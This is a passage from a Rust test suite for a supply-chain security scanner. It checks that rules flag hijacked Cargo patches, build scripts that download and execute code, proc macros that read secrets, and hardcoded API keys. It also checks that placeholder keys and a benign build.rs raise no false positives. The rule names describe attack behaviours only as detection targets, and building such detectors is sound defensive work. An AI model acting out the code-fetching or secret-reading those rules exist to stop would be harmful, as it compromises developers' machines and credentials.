    assert_detected(&rep_unsafe, "Cargo.toml", RuleId::CargoPatchUnpinnedOrHttpHijack);
    assert_detected(&rep_unsafe, "build.rs", RuleId::BuildScriptShellOrExecDownload);
    assert_detected(&rep_unsafe, "evil_macro", RuleId::ProcMacroHostFsWriteOrSecretRead);

    let secret_hits = rep_unsafe
        .findings
        .iter()
        .filter(|f| f.rule == RuleId::HardcodedSecret)
        .count();
    assert_eq!(
        secret_hits, 14,
        "expected all 14 live modern API keys detected, got {secret_hits}: {:?}",
        rep_unsafe
            .findings
            .iter()
            .filter(|f| f.rule == RuleId::HardcodedSecret)
            .map(|f| &f.detail)
            .collect::<Vec<_>>()
    );

    // --- SAFE SUPPLY CHAIN & TEST-FIXTURE / LOW-ENTROPY SECRET REJECTION (0 FINDINGS!) ---
    let safe_secrets_lib = [
        r#"
            #[proc_macro]
            pub fn pure_macro(input: TokenStream) -> TokenStream {
                input
            }

            // Placeholder, low-entropy, docs example and snake_case identifiers MUST NOT trigger FPs!
            const FIXTURE_ANTHROPIC: &str = ""#, "sk-ant-", "api03-example-placeholder-000000000000000000000000000\";\n",
        "            const FIXTURE_OPENAI: &str = \"", "sk-proj-", "your_openai_dummy_placeholder_key_for_docs_000000\";\n",
        "            const FIXTURE_STRIPE: &str = \"", "sk_", "live_", "000000000000000000000000\";\n",
        "            const FIXTURE_GITHUB: &str = \"", "ghp_", "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx\";\n",
        "            const FIXTURE_AWS_DOC: &str = \"", "AKIA", "IOSFODNN7EXAMPLE\";\n",
        "            const FIXTURE_SNAKE_RESEND: &str = \"re_process_invalid_request_payload_handler\";\n",
        "            const FIXTURE_HF_LOW_ENT: &str = \"", "hf_", "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\";\n",
        "            const FIXTURE_SLACK_DUMMY: &str = \"", "xox", "b-", "dummy-test-placeholder-00000000000000000000\";\n",
    ].concat();
    let rep_safe = analyze_files(&[
        (
            "Cargo.toml",
            r#"
[package]
name = "supply_chain_safe"
version = "0.1.0"
edition = "2021"

[patch.crates-io]
serde = { git = "https://github.com/serde-rs/serde", rev = "0123456789abcdef0123456789abcdef01234567" }
local_helper = { path = "./crates/local_helper" }
"#,
        ),
        (
            "build.rs",
            r#"
            fn main() {
                let _ = std::process::Command::new("git")
                    .args(["rev-parse", "HEAD"])
                    .output();
                println!("cargo:rerun-if-changed=build.rs");
            }
            "#,
        ),
        ("src/lib.rs", safe_secrets_lib.as_str()),
    ]);

    assert!(
        rep_safe.findings.is_empty(),
        "FALSE POSITIVES on safe supply-chain & fixture secrets: {:?}",
        rep_safe
            .findings
            .iter()
            .map(|f| (&f.code, &f.function, &f.detail))
            .collect::<Vec<_>>()
    );
}
